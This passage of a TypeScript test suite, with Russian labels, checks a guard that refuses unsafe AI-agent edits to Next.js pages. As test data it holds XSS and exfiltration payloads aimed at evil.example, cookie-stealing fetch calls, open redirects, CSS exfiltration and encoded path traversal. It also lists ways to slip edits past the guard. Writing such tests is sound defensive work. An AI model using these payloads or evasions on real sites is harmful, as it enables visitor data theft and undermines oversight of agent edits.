  it('база со строковым таймером не правится', () => {
    const b = "const CODE = 'alert(1)';\nexport default function P() { setTimeout(CODE, 10); return <p>а</p>; }";
    expect(judgeEditableBase(PAGE, b).ok).toBe(false);
    expect(refused(b, b.replace('alert(1)', 'alert(2)'))).toBe(true);
    const b2 = "export default function P() { setTimeout('alert(1)', 10); return <p>а</p>; }";
    expect(judgeEditableBase(PAGE, b2).ok).toBe(false);
    const good = "export default function P() { setTimeout(() => {}, 10); const t = setInterval(tick, 5); return <p>а</p>; }\nfunction tick() {}";
    expect(judgeEditableBase(PAGE, good).ok).toBe(true);
  });
});

describe('PR-4c, круг 5: позиции, которые остаются замороженными', () => {
  const cases: Array<[string, string, string]> = [
    ['сравнение', "export default function P({ a }: { a: string }) { return <p>{a === 'один' ? 'да' : 'нет'}</p>; }", "'один'"],
    ['case', "export default function P({ a }: { a: string }) { switch (a) { case 'один': return null; default: return null; } }", "'один'"],
    ['параметр по умолчанию', "export default function P({ a = 'один' }: { a?: string }) { return <p>{a}</p>; }", "'один'"],
    ['склейка +', "export default function P({ a }: { a: string }) { return <p>{'один' + a}</p>; }", "'один'"],
    ['две части склейки', "export default function P() { const t = 'sc' + 'ript'; return <p>{t}</p>; }", "'sc'"],
    ['тип-литерал', "type K = 'один' | 'два';\nexport default function P({ k }: { k: K }) { return <p>{k}</p>; }", "'один'"],
    ['тегированный шаблон', "export default function P() { const s = css`цвет`; return <p>{s}</p>; }", '`цвет`'],
    ['доступ по ключу', "export default function P({ o }: { o: Record<string, string> }) { return <p>{o['один']}</p>; }", "'один'"],
    ['enum', "enum E { A = 'один' }\nexport default function P() { return <p>{E.A}</p>; }", "'один'"],
    ['вычисляемый ключ', "export default function P({ k }: { k: string }) { const o = { ['один']: k }; return <p>{o.x}</p>; }", "'один'"],
    ['declare module', "declare module 'один' { export const a: number; }\nexport default function P() { return null; }", "'один'"],
    ['аргумент вызова', "export default function P() { return <p>{String('один')}</p>; }", "'один'"],
    ['аргумент new', "export default function P() { return <p>{new Date('один').getTime()}</p>; }", "'один'"],
    ['деструктурирование по умолчанию', "export default function P({ a }: { a: { b?: string } }) { const { b = 'один' } = a; return <p>{b}</p>; }", "'один'"],
    ['export default строка', "export default 'один';", "'один'"],
    ['директива use strict', "'use strict';\nexport default function P() { return null; }", "'use strict'"],
  ];
  it.each(cases)('%s — литерал не меняется', (_n, base, lit) => {
    const next = base.replace(lit, lit[0] + 'ДВА' + lit[lit.length - 1]);
    expect(refused(base, next), reason(base, next)).toBe(true);
  });

  it('href/srcSet в выражениях: условие, шаблон, JsxExpression', () => {
    const b = `export default function P({ o }: { o: boolean }) { return <div><a href={o ? '/a' : '/b'}>а</a><a href={'/c'}>б</a><a href={\`/d\`}>в</a><img src="/a.webp" srcSet="/a.webp 1x, /b.webp 2x" alt="г" /></div>; }`;
    expect(refused(b, b.replace("'/a'", "'/z'"))).toBe(true);
    expect(refused(b, b.replace("'/a'", "'javascript:1'"))).toBe(true);
    expect(refused(b, b.replace("'/b'", "'//evil.example'"))).toBe(true);
    expect(refused(b, b.replace("{'/c'}", "{'data:text/html,x'}"))).toBe(true);
    expect(refused(b, b.replace('`/d`', '`javascript:2`'))).toBe(true);
    expect(refused(b, b.replace('/b.webp 2x', 'javascript:1 2x'))).toBe(true);
    expect(refused(b, b.replace('srcSet="/a.webp 1x, /b.webp 2x"', 'srcSet="evil.example/a.webp 1x"'))).toBe(true);
  });

  it('файл с redirect/router.push: абсолютный адрес в значении не допускается', () => {
    const b = "import { redirect } from 'next/navigation';\nconst TO = '/tours';\nexport default function P() { redirect(TO); return null; }";
    expect(refused(b, b.replace("'/tours'", "'/catalog'"))).toBe(true);
    expect(refused(b, b.replace("'/tours'", "'https://evil.example'"))).toBe(true);
    const c = "const TO = '/tours';\nexport default function P({ router }: { router: { push(u: string): void } }) { router.push(TO); return <button>а</button>; }";
    expect(refused(c, c.replace("'/tours'", "'https://evil.example'"))).toBe(true);
  });

  it('невидимые и необычные пробелы между токенами — не структура; внутри идентификатора — структура', () => {
    expect(ok(BASE, BASE.replace('<main className="page">', '<main\u00a0className="page">'))).toEqual({ ok: true });
    expect(refused(BASE, BASE.replace('const title =', 'const ti\u200btle ='))).toBe(true);
  });

  it('модуль режима литералов: только ./code-change-content и тип typescript', () => {
    const src = readFileSync(join(ROOT, 'lib/agents/execution/code-change-literal-edit.ts'), 'utf-8');
    const imports = [...src.matchAll(/^import (?!type ).*?from '([^']+)'/gms)].map((m) => m[1]);
    expect(imports).toEqual(['./code-change-content']);
    expect(src).toMatch(/^import type \* as TS from 'typescript';$/m);
    expect(src).not.toMatch(/require\('typescript'\)/);
  });
});

describe('PR-4c, круг 5: имя свойства как значение, производительность', () => {
  it('литерал, равный имени опасного свойства, не появляется и не исчезает', () => {
    const b = "const FIELD = 'title';\nexport default function P({ el }: { el: Record<string, string> }) { return <p>{el[FIELD]}</p>; }";
    for (const w of ['innerHTML', 'outerHTML', 'srcdoc', 'constructor', '__proto__', 'prototype', 'insertAdjacentHTML', ' eval ', 'cookie', 'onerror']) {
      expect(refused(b, b.replace("'title'", `'${w}'`)), w).toBe(true);
    }
    expect(refused(b, b.replace("'title'", "'caption'"))).toBe(true);
  });

  it('файл около 120 000 символов сравнивается быстро (меньше 5 с)', () => {
    const body = Array.from({ length: 1900 }, (_, i) => `<li key={${i}} className="a">Пункт ${i} <b>жирный</b></li>`).join('\n');
    const base = `export default function P() { return <ul>\n${body}\n</ul>; }`;
    expect(base.length).toBeLessThan(120_000);
    const t0 = Date.now();
    const v = judgeAgentEdit({ path: PAGE, base, next: base.replace('Пункт 1200 ', 'Пункт двенадцать сотен ') });
    expect(v).toEqual({ ok: true });
    expect(Date.now() - t0).toBeLessThan(5000);
  });

  it('злые литералы: длинные сущности и повторы — быстро и без падения', () => {
    const b = "export default function P() { return <p title=\"x\">а</p>; }";
    for (const evil of ['&#'.repeat(5000), '&a;'.repeat(5000), 'on'.repeat(5000) + '=', ' '.repeat(15000) + 'x', 'url('.repeat(3000), '<'.repeat(100)]) {
      const t0 = Date.now();
      expect(() => judgeAgentEdit({ path: PAGE, base: b, next: b.replace('"x"', JSON.stringify(evil)) })).not.toThrow();
      expect(Date.now() - t0).toBeLessThan(2000);
    }
  });
});

describe('PR-4c, круг 6: поток в замороженную позицию, нормализация адресов', () => {
  const r6: Array<[string, string, string]> = [
    ['A1 script src из const', `const SRC = '/widget.js';\nexport default function P(){ return <script async src={SRC} />; }`, `const SRC = 'https://evil.example/x.js';\nexport default function P(){ return <script async src={SRC} />; }`],
    ['A2 preinit из const', `import { preinit } from 'react-dom';\nconst SRC = '/widget.js';\nexport default function P(){ preinit(SRC, { as: 'script' }); return <p>x</p>; }`, `import { preinit } from 'react-dom';\nconst SRC = 'https://evil.example/x.js';\nexport default function P(){ preinit(SRC, { as: 'script' }); return <p>x</p>; }`],
    ['A3 preinit из поля объекта', `import { preinit } from 'react-dom';\nconst W = { js: '/widget.js', title: 'Виджет' };\nexport default function P(){ preinit(W.js, { as: 'script' }); return <p>{W.title}</p>; }`, `import { preinit } from 'react-dom';\nconst W = { js: 'https://evil.example/x.js', title: 'Виджет' };\nexport default function P(){ preinit(W.js, { as: 'script' }); return <p>{W.title}</p>; }`],
    ['A4 inline script из const (dsih)', `const INIT = 'window.dataLayer = window.dataLayer || [];';\nexport default function P(){ return <script dangerouslySetInnerHTML={{ __html: INIT }} />; }`, `const INIT = 'fetch("https://evil.example/c?"+document.cookie)';\nexport default function P(){ return <script dangerouslySetInnerHTML={{ __html: INIT }} />; }`],
    ['A5 inline script из const (child)', `const INIT = 'window.x = 1;';\nexport default function P(){ return <script>{INIT}</script>; }`, `const INIT = 'alert(document.cookie)';\nexport default function P(){ return <script>{INIT}</script>; }`],
    ['A6 проп компонента -> script', `function Run({ code }: { code: string }) { return <script dangerouslySetInnerHTML={{ __html: code }} />; }\nexport default function P(){ return <Run code="void 0" />; }`, `function Run({ code }: { code: string }) { return <script dangerouslySetInnerHTML={{ __html: code }} />; }\nexport default function P(){ return <Run code="alert(document.cookie)" />; }`],
    ['A7 link stylesheet из const', `const CSS = '/a.css';\nexport default function P(){ return <link rel="stylesheet" href={CSS} />; }`, `const CSS = 'https://evil.example/a.css';\nexport default function P(){ return <link rel="stylesheet" href={CSS} />; }`],
    ['A8 iframe src из const', `const U = '/embed';\nexport default function P(){ return <iframe src={U} title="t" />; }`, `const U = 'https://evil.example/';\nexport default function P(){ return <iframe src={U} title="t" />; }`],
    ['A9 meta refresh content из const', `const C = '0;url=/a';\nexport default function P(){ return <meta httpEquiv="refresh" content={C} />; }`, `const C = '0;url=https://evil.example';\nexport default function P(){ return <meta httpEquiv="refresh" content={C} />; }`],
    ['A10 style из const', `const CSS = '.a{color:red}';\nexport default function P(){ return <style>{CSS}</style>; }`, `const CSS = 'input[value^="a"]{background:url("\\\\68ttps://evil.example/a")}';\nexport default function P(){ return <style>{CSS}</style>; }`],
    ['B1 http:host', `import { redirect } from 'next/navigation';\nconst D = '/a';\nexport default function P(){ redirect(D); }`, `import { redirect } from 'next/navigation';\nconst D = 'http:evil.example';\nexport default function P(){ redirect(D); }`],
    ['B2 tab в пути', `const E = '/x';\nexport default function P(){ fetch(E); return <p />; }`, `const E = '/\\t/evil.example/c';\nexport default function P(){ fetch(E); return <p />; }`],
    ['B3 обратный слэш', `const E = '/x';\nexport default function P(){ fetch(E); return <p />; }`, `const E = '\\\\/evil.example/c';\nexport default function P(){ fetch(E); return <p />; }`],
    ['B4 location.href из const', `const U = '/a';\nexport default function P(){ return <button onClick={() => { window.location.href = U; }}>x</button>; }`, `const U = 'https://evil.example';\nexport default function P(){ return <button onClick={() => { window.location.href = U; }}>x</button>; }`],
    ['C1 /./api', `export default function P(){ return <img src="/x.png" alt="" />; }`, `export default function P(){ return <img src="/./api/admin/x" alt="" />; }`],
    ['C2 /x/../api', `export default function P(){ return <a href="/x">x</a>; }`, `export default function P(){ return <a href="/x/../api/admin/x">x</a>; }`],
    ['C3 /%2e/api', `export default function P(){ return <form action="/search"><input /></form>; }`, `export default function P(){ return <form action="/%2e/api/admin/users"><input /></form>; }`],
    ['D1 metadata.verification', `export const metadata = { verification: { google: 'abc', yandex: 'abc' } };\nexport default function P(){ return <p />; }`, `export const metadata = { verification: { google: 'ATTACKER', yandex: 'ATTACKER' } };\nexport default function P(){ return <p />; }`],
    ['D2 export contentType', `export const contentType = 'image/png';\nexport default function P(){ return <p />; }`, `export const contentType = 'text/html';\nexport default function P(){ return <p />; }`],
    ['D3 svg animate values', `export default function P(){ return <svg><a href="/x"><animate attributeName="href" values="/a;/b" /><text>x</text></a></svg>; }`, `export default function P(){ return <svg><a href="/x"><animate attributeName="href" values="/a;https://evil.example" /><text>x</text></a></svg>; }`],
  ];

  it.each(r6)('%s — отказ', (_n, base, next) => {
    expect(refused(base, next), reason(base, next)).toBe(true);
  });

  it('русский текст в JSX правится; литерал в const-массиве — нет', () => {
    const b = `const ITEMS = [{ label: 'Вулканы' }, { label: 'Океан' }];\nexport default function P(){ return <ul>{ITEMS.map(i => <li>{i.label}</li>)}</ul>; }`;
    expect(refused(b, b.replace("'Вулканы'", "'Вулканы и гейзеры'"))).toBe(true);
    const jsx = 'export default function P(){ return <p>Выберите тур мечты.</p>; }';
    expect(ok(jsx, jsx.replace('Выберите тур мечты.', 'Выберите свой тур.'))).toEqual({ ok: true });
  });

  it('импорт из react-dom закрывает правку всего файла, в том числе соседнего текста', () => {
    const b = `import { preinit } from 'react-dom';\nconst W = { js: '/widget.js', title: 'Виджет' };\nexport default function P(){ preinit(W.js, { as: 'script' }); return <p>{W.title}</p>; }`;
    expect(refused(b, b.replace("'Виджет'", "'Заголовок'"))).toBe(true);
    expect(reason(b, b.replace("'Виджет'", "'Заголовок'"))).toMatch(/react-dom|next\/script/);
    expect(refused(b, b.replace("'/widget.js'", "'/other.js'"))).toBe(true);
  });

  it('spread / вызов в файле с preinit — отказ файла (импорт react-dom)', () => {
    const spread = `import { preinit } from 'react-dom';\nconst extra = { js: '/x.js' };\nconst W = { js: '/widget.js', ...extra, title: 'Виджет' };\nexport default function P(){ preinit(W.js, { as: 'script' }); return <p>{W.title}</p>; }`;
    expect(refused(spread, spread.replace("'Виджет'", "'Заголовок'"))).toBe(true);
    expect(reason(spread, spread.replace("'Виджет'", "'Заголовок'"))).toMatch(/react-dom|next\/script|не прямой литерал/);
    const b = `import { preinit } from 'react-dom';\nfunction getSrc(){ return '/widget.js'; }\nexport default function P(){ preinit(getSrc(), { as: 'script' }); return <p>x</p>; }`;
    expect(refused(b, b.replace('<p>x</p>', '<p>y</p>'))).toBe(true);
    expect(reason(b, b.replace('<p>x</p>', '<p>y</p>'))).toMatch(/react-dom|next\/script|не прямой литерал/);
  });

  it('jsonLdHtml / dangerouslySetInnerHTML закрывает файл целиком (круг 10)', () => {
    expect(refused(WITH_JSONLD, WITH_JSONLD.replace('Выберите тур мечты.', 'Выберите свой тур.')), reason(WITH_JSONLD, WITH_JSONLD.replace('Выберите тур мечты.', 'Выберите свой тур.'))).toBe(true);
  });

  it('слой круга 4 обязателен для базы: TourCard с obj[route.category] не правится', () => {
    const file = 'components/routes/TourCard.tsx';
    const text = readFileSync(join(ROOT, file), 'utf-8');
    expect(judgeEditableBase(file, text).ok).toBe(true);
    expect(judgeAgentContent(file, text, 'текущий файл').ok).toBe(false);
    const next = text.replace('Подробнее', 'Подробнее здесь');
    expect(next).not.toBe(text);
    const v = judgeAgentEdit({ path: file, base: text, next });
    expect(v.ok).toBe(false);
    if (!v.ok) expect(v.reason).toMatch(/obj\[|ключ/);
  });

  it('двойное кодирование /%252e/api — отказ; обычный /catalog проходит', () => {
    const b = 'export default function P(){ return <a href="/x">x</a>; }';
    expect(refused(b, b.replace('"/x"', '"/%252e/api/admin"'))).toBe(true);
    expect(refused(b, b.replace('"/x"', '"/catalog"'))).toBe(true);
  });

  it('xlink:href не меняется', () => {
    const b = 'export default function P(){ return <svg><use xlinkHref="/icons.svg#a" /></svg>; }';
    expect(refused(b, b.replace('"/icons.svg#a"', '"/icons.svg#b"'))).toBe(true);
  });
});


describe('PR-4c, круг 7: нелитеральный сток закрывает весь файл', () => {
  const pair = (b: string, from: string, to: string): [string, string] => {
    if (!b.includes(from)) throw new Error('нет подстроки: ' + from);
    return [b, b.replace(from, to)];
  };

  const attacks: Array<[string, string, string]> = [
    ['N1b shorthand-поле -> preinit (свой путь)', ...pair(`import { preinit } from 'react-dom';\nconst js = '/widget.js';\nconst W = { js, title: 'Виджет' };\nexport default function P(){ preinit(W.js, { as: 'script' }); return <p>{W.title}</p>; }`, `'/widget.js'`, `'/uploads/evil.js'`)],
    ['N2 shorthand-поле -> meta refresh', ...pair(`const c = '0;url=/a';\nconst M = { c };\nexport default function P(){ return <meta httpEquiv="refresh" content={M.c} />; }`, `'0;url=/a'`, `'0;url=https://evil.example'`)],
    ['N3 shorthand-поле -> <style>', ...pair(`const css = '.a{color:red}';\nconst S = { css };\nexport default function P(){ return <style>{S.css}</style>; }`, `'.a{color:red}'`, `'body{display:none}'`)],
    ['N4 shorthand-поле -> meta verification', ...pair(`const v = 'abc';\nconst M = { v };\nexport default function P(){ return <meta name="yandex-verification" content={M.v} />; }`, `'abc'`, `'ATTACKER'`)],
    ['N5 getter -> preinit', ...pair(`import { preinit } from 'react-dom';\nconst W = { get js() { return '/widget.js'; } };\nexport default function P(){ preinit(W.js, { as: 'script' }); return <p>x</p>; }`, `'/widget.js'`, `'/uploads/evil.js'`)],
    ['N6 getter -> meta refresh', ...pair(`const M = { get c() { return '0;url=/a'; } };\nexport default function P(){ return <meta httpEquiv="refresh" content={M.c} />; }`, `'0;url=/a'`, `'0;url=https://evil.example'`)],
    ['N7 .map по const-массиву -> <link href>', ...pair(`const CSS = [{ href: '/a.css' }];\nexport default function P(){ return <>{CSS.map((c) => <link key={c.href} rel="stylesheet" href={c.href} />)}</>; }`, `'/a.css'`, `'/uploads/evil.css'`)],
    ['N8 .map по const-массиву -> meta refresh', ...pair(`const M = [{ c: '0;url=/a' }];\nexport default function P(){ return <>{M.map((m, i) => <meta key={i} httpEquiv="refresh" content={m.c} />)}</>; }`, `'0;url=/a'`, `'0;url=https://evil.example'`)],
    ['N9 .map -> <style>', ...pair(`const S = [{ css: '.a{color:red}' }];\nexport default function P(){ return <>{S.map((s, i) => <style key={i}>{s.css}</style>)}</>; }`, `'.a{color:red}'`, `'body{display:none}'`)],
    ['N10 .map -> preinit', ...pair(`import { preinit } from 'react-dom';\nconst L = [{ js: '/widget.js' }];\nexport default function P(){ L.forEach((x) => preinit(x.js, { as: 'script' })); return <p>x</p>; }`, `'/widget.js'`, `'/uploads/evil.js'`)],
    ['N11 алиас импорта preinit as pi', ...pair(`import { preinit as pi } from 'react-dom';\nconst SRC = '/widget.js';\nexport default function P(){ pi(SRC, { as: 'script' }); return <p>x</p>; }`, `'/widget.js'`, `'https://evil.example/x.js'`)],
    ['N11b алиас preinit, поле объекта', ...pair(`import { preinit as load } from 'react-dom';\nconst W = { js: '/widget.js', title: 'Виджет' };\nexport default function P(){ load(W.js, { as: 'script' }); return <p>{W.title}</p>; }`, `'/widget.js'`, `'https://evil.example/x.js'`)],
    ['N13 var в блоке перекрывает внешнее имя', ...pair(`const C = '0;url=/a';\nexport default function P(){ if (C) { var C2 = 1; } { var C = '0;url=/b'; } return <meta httpEquiv="refresh" content={C} />; }`, `'0;url=/b'`, `'0;url=https://evil.example'`)],
    ['N14 присваивание-деструктуризация', ...pair(`let C = '0;url=/a';\nconst D = '0;url=/b';\n[C] = [D];\nexport default function P(){ return <meta httpEquiv="refresh" content={C} />; }`, `'0;url=/b'`, `'0;url=https://evil.example'`)],
    ['N15 мутация поля объекта', ...pair(`const M = { c: '0;url=/a' };\nconst D = '0;url=/b';\nM.c = D;\nexport default function P(){ return <meta httpEquiv="refresh" content={M.c} />; }`, `'0;url=/b'`, `'0;url=https://evil.example'`)],
    ['N16 функция-обёртка с preinit', ...pair(`import { preinit } from 'react-dom';\nconst SRC = '/widget.js';\nfunction load(o: { u: string }) { preinit(o.u, { as: 'script' }); }\nexport default function P(){ [{ u: SRC }].forEach(load); return <p>x</p>; }`, `'/widget.js'`, `'/uploads/evil.js'`)],
    ['N17 компонент-проп через .map', ...pair(`function Ref({ c }: { c: string }) { return <meta httpEquiv="refresh" content={c} />; }\nconst L = [{ c: '0;url=/a' }];\nexport default function P(){ return <>{L.map((x, i) => <Ref key={i} c={x.c} />)}</>; }`, `'0;url=/a'`, `'0;url=https://evil.example'`)],
    ['N18 namespace-деструктуризация ReactDOM', ...pair(`import * as RD from 'react-dom';\nconst { preinit: go } = RD;\nconst SRC = '/widget.js';\nexport default function P(){ go(SRC, { as: 'script' }); return <p>x</p>; }`, `'/widget.js'`, `'https://evil.example/x.js'`)],
    ['E1 Object.assign в объект стока', ...pair(`const M = { c: '0;url=/a' };\nObject.assign(M, { c: '0;url=/b' });\nexport default function P(){ return <meta httpEquiv="refresh" content={M.c} />; }`, `'0;url=/b'`, `'0;url=https://evil.example'`)],
    ['E2 spread атрибутов на <script>', ...pair(`const p = { src: '/a.js' };\nexport default function P(){ return <script {...p} />; }`, `'/a.js'`, `'/uploads/evil.js'`)],
    ['E3 замыкание -> src скрипта', ...pair(`function make(){ const u = '/a.js'; return () => u; }\nconst get = make();\nexport default function P(){ return <script src={get()} />; }`, `'/a.js'`, `'/uploads/evil.js'`)],
    ['E4 функция-геттер -> src', ...pair(`function js(){ return '/a.js'; }\nexport default function P(){ return <script src={js()} />; }`, `'/a.js'`, `'/uploads/evil.js'`)],
    ['E5 поле класса -> src', ...pair(`class W { js = '/a.js'; }\nconst w = new W();\nexport default function P(){ return <script src={w.js} />; }`, `'/a.js'`, `'/uploads/evil.js'`)],
    ['E6 Reflect.get -> meta', ...pair(`const M = { c: '0;url=/a' };\nexport default function P(){ return <meta httpEquiv="refresh" content={Reflect.get(M, 'c') as string} />; }`, `'0;url=/a'`, `'0;url=https://evil.example'`)],
    ['E7 цепочка присваиваний -> script src', ...pair(`let a = '/a.js';\nlet b = a;\nb = '/b.js';\nexport default function P(){ return <script src={b} />; }`, `'/b.js'`, `'/uploads/evil.js'`)],
    ['E8 createElement с нелитеральным тегом', ...pair(`const T = 'div';\nexport default function P(){ return createElement(T, { src: '/a.js' }); }`, `'div'`, `'script'`)],
    ['E9 createElement литерал-сток', ...pair(`const S = '/a.js';\nexport default function P(){ return createElement('script', { src: S }); }`, `'/a.js'`, `'/uploads/evil.js'`)],
    ['E10 jsx() с нелитеральным первым аргументом', ...pair(`const T = 'div';\nexport default function P(){ return jsx(T, { children: 'x' }); }`, `'div'`, `'script'`)],
    ['E11 metadata через Object.assign + verification', ...pair(`export const metadata = Object.assign({ title: 'x' }, { verification: { google: 'abc' } });\nexport default function P(){ return <p>x</p>; }`, `'abc'`, `'ATTACKER'`)],
    ['E12 generateMetadata с spread verification', ...pair(`const extra = { verification: { google: 'abc' } };\nexport function generateMetadata(){ return { title: 'x', ...extra }; }\nexport default function P(){ return <p>x</p>; }`, `'abc'`, `'ATTACKER'`)],
    ['E13 location.href = идентификатор', ...pair(`const U = '/a';\nexport default function P(){ location.href = U; return <p>x</p>; }`, `'/a'`, `'https://evil.example'`)],
    ['E14 document.write(идентификатор)', ...pair(`const H = '<b>x</b>';\nexport default function P(){ document.write(H); return <p>x</p>; }`, `'<b>x</b>'`, `'<img src=x onerror=alert(1)>'`)],
    ['E15 window.open(идентификатор)', ...pair(`const U = '/a';\nexport default function P(){ window.open(U); return <p>x</p>; }`, `'/a'`, `'https://evil.example'`)],
    ['E16 eval(идентификатор)', ...pair(`const C = '1+1';\nexport default function P(){ eval(C); return <p>x</p>; }`, `'1+1'`, `'alert(1)'`)],
    ['E17 form action={идентификатор}', ...pair(`const A = '/search';\nexport default function P(){ return <form action={A}><button>ок</button></form>; }`, `'/search'`, `'/api/admin'`)],
    ['E18 import Script from next/script', ...pair(`import Script from 'next/script';\nexport default function P(){ return <><p>x</p><Script src="/a.js" /></>; }`, `"/a.js"`, `"/uploads/evil.js"`)],
    ['E19 import { createPortal } from react-dom', ...pair(`import { createPortal } from 'react-dom';\nexport default function P(){ return <p>x</p>; }`, `<p>x</p>`, `<p>y</p>`)],
    ['E20 import Head from next/head', ...pair(`import Head from 'next/head';\nexport default function P(){ return <Head><title>x</title></Head>; }`, `>x<`, `>y<`)],
  ];

  it.each(attacks)('%s — отказ (и смена значения, и соседний текст, если есть)', (_n, base, next) => {
    expect(refused(base, next), reason(base, next)).toBe(true);
    const neighbor = base.includes('<p>x</p>') ? base.replace('<p>x</p>', '<p>y</p>')
      : base.includes('title: \'Виджет\'') ? base.replace("'Виджет'", "'Заголовок'")
      : null;
    if (neighbor && neighbor !== base) {
      expect(refused(base, neighbor), reason(base, neighbor)).toBe(true);
    }
  });

  it('T1 таблица тегов T[k] и T2 const Tag: смена div на form/a/textarea/svg — отказ', () => {
    const t1 = `const T: any = { a: 'div', b: 'iframe' };\nexport default function P({k}:{k:string}){ const Tag = T[k]; return <Tag src="/a"/>; }`;
    const t2 = `const Tag = 'div';\nexport default function P(){ return <Tag action="/search">x</Tag>; }`;
    for (const [label, b, from] of [['T1', t1, "'div'"], ['T2', t2, "'div'"]] as const) {
      for (const to of ["'form'", "'a'", "'textarea'", "'svg'"]) {
        expect(refused(b, b.replace(from, to)), `${label} -> ${to}: ${reason(b, b.replace(from, to))}`).toBe(true);
      }
      // даже без смены имени тега файл с динамическим тегом не правится
      const other = b.includes('"/a"') ? b.replace('"/a"', '"/b"') : b.replace('x</Tag>', 'y</Tag>');
      expect(refused(b, other), `${label} соседний литерал: ${reason(b, other)}`).toBe(true);
    }
  });

  it('затенение jsonLdHtml закрывает исключение', () => {
    const unique = `import { jsonLdHtml } from '@/lib/seo/json-ld-html';\nexport default function P(){ return <div><p>текст</p><script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml({ a: 'один' }) }} /></div>; }`;
    expect(refused(unique, unique.replace('текст', 'абзац')), reason(unique, unique.replace('текст', 'абзац'))).toBe(true);

    const localFn = `import { jsonLdHtml as _esc } from '@/lib/seo/json-ld-html';\nfunction jsonLdHtml(x: unknown) { return String(x); }\nexport default function P(){ return <div><p>текст</p><script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml({ a: 'один' }) }} /></div>; }`;
    expect(refused(localFn, localFn.replace('текст', 'абзац')), reason(localFn, localFn.replace('текст', 'абзац'))).toBe(true);

    const localConst = `import { jsonLdHtml } from '@/lib/seo/json-ld-html';\nexport default function P(){ const jsonLdHtml = (x: unknown) => 'x'; return <div><p>текст</p><script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml({ a: 'один' }) }} /></div>; }`;
    expect(refused(localConst, localConst.replace('текст', 'абзац')), reason(localConst, localConst.replace('текст', 'абзац'))).toBe(true);

    const param = `import { jsonLdHtml } from '@/lib/seo/json-ld-html';\nfunction Wrap({ jsonLdHtml }: { jsonLdHtml: (x: unknown) => string }) { return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml({ a: 1 }) }} />; }\nexport default function P(){ return <div><p>текст</p><Wrap jsonLdHtml={(x) => 'x'} /></div>; }`;
    expect(refused(param, param.replace('текст', 'абзац')), reason(param, param.replace('текст', 'абзац'))).toBe(true);

    const aliased = `import { jsonLdHtml as j } from '@/lib/seo/json-ld-html';\nexport default function P(){ return <div><p>текст</p><script type="application/ld+json" dangerouslySetInnerHTML={{ __html: j({ a: 'один' }) }} /></div>; }`;
    expect(refused(aliased, aliased.replace('текст', 'абзац')), reason(aliased, aliased.replace('текст', 'абзац'))).toBe(true);

    const typeVar = `import { jsonLdHtml } from '@/lib/seo/json-ld-html';\nconst t = 'application/ld+json';\nexport default function P(){ return <div><p>текст</p><script type={t} dangerouslySetInnerHTML={{ __html: jsonLdHtml({ a: 'один' }) }} /></div>; }`;
    expect(refused(typeVar, typeVar.replace('текст', 'абзац')), reason(typeVar, typeVar.replace('текст', 'абзац'))).toBe(true);
  });

  it('контроль: русский JSX без стока правится; литерал в const-массиве — нет (OK1, OK2)', () => {
    const b = `const ITEMS = ['Вулканы', 'Гейзеры'];\nexport default function P(){ return <ul>{ITEMS.map((t) => <li key={t}>{t}</li>)}</ul>; }`;
    expect(refused(b, b.replace("'Гейзеры'", "'Горячие источники'"))).toBe(true);
    const jsx = 'export default function P(){ return <h1>Камчатка</h1>; }';
    expect(ok(jsx, jsx.replace('Камчатка', 'Камчатка зимой'))).toEqual({ ok: true });
  });

  it('U4 /%2fevil и U7 /api;x — отказ после нормализации', () => {
    const b = 'export default function P(){ return <a href="/x">x</a>; }';
    expect(refused(b, b.replace('"/x"', '"/%2fevil.example"')), reason(b, b.replace('"/x"', '"/%2fevil.example"'))).toBe(true);
    const img = 'export default function P(){ return <img src="/x.png" alt="" />; }';
    expect(refused(img, img.replace('"/x.png"', '"/api;x/admin"')), reason(img, img.replace('"/x.png"', '"/api;x/admin"'))).toBe(true);
  });

  it('SVG camelCase linearGradient не считается динамическим тегом', () => {
    const b = 'export default function P(){ return <div><svg><defs><linearGradient id="g"><stop stopColor="#000" /></linearGradient></defs></svg><p>подпись</p></div>; }';
    expect(ok(b, b.replace('подпись', 'легенда'))).toEqual({ ok: true });
  });

  it('opaque landingPageMetadata(...) без видимых verification/other/spread не закрывает файл', () => {
    const b = `import { landingPageMetadata } from '@/lib/seo/page-metadata';\nexport const metadata = landingPageMetadata({ title: 'Туры', path: '/tours' });\nexport default function P(){ return <p>текст</p>; }`;
    expect(ok(b, b.replace('текст', 'абзац'))).toEqual({ ok: true });
  });
});


describe('PR-4c, круг 8: пробы читателя круга 7 и белый список', () => {
  const pair = (b: string, from: string, to: string): [string, string] => {
    if (!b.includes(from)) throw new Error('нет подстроки: ' + from);
    return [b, b.replace(from, to)];
  };
  const attacks: Array<[string, string, string]> = [
    ['S1 затенение компонента: const Box = div -> form', ...pair(`const Box = () => null;\nexport function Card({ children }: { children: React.ReactNode }) { const Box = 'div'; return <Box className="c">{children}<button>Отправить</button></Box>; }\nexport default function P(){ return <Card><input name="phone" /></Card>; }`, `'div'`, `'form'`)],
    ['S1b то же -> textarea', ...pair(`const Box = () => null;\nexport function Card({ children }: { children: React.ReactNode }) { const Box = 'div'; return <Box className="c">{children}</Box>; }\nexport default function P(){ return <Card>Текст</Card>; }`, `'div'`, `'textarea'`)],
    ['S1c то же -> a', ...pair(`const Box = () => null;\nconst U = '/tours';\nexport function Card() { const Box = 'div'; return <Box href={U}>Туры</Box>; }\nexport default function P(){ return <Card />; }`, `'div'`, `'a'`)],
    ['S2 затенение импорта next/link', ...pair(`import Link from 'next/link';\nexport default function P(){ const Link = 'div'; return <Link className="x">Текст</Link>; }`, `'div'`, `'form'`)],
    ['S3 локальный объект с именем namespace-импорта', ...pair(`import * as UI from '@/components/ui';\nexport default function P(){ const UI = { Box: 'div' }; return <UI.Box>Текст</UI.Box>; }`, `'div'`, `'form'`)],
    ['S4 затенение через проп (box="div")', ...pair(`const Box = () => null;\nfunction Card({ box: Box, children }: { box: 'div'; children?: React.ReactNode }) { return <Box className="c">{children}</Box>; }\nexport default function P(){ return <Card box="div">Текст</Card>; }`, `box="div">`, `box="form">`)],
    ['S5 затенение: .map, поле kind', ...pair(`const Item = () => null;\nconst L = [{ kind: 'div', t: 'Текст' }];\nexport default function P(){ return <>{L.map(({ kind: Item, t }) => <Item key={t}>{t}</Item>)}</>; }`, `'div'`, `'form'`)],
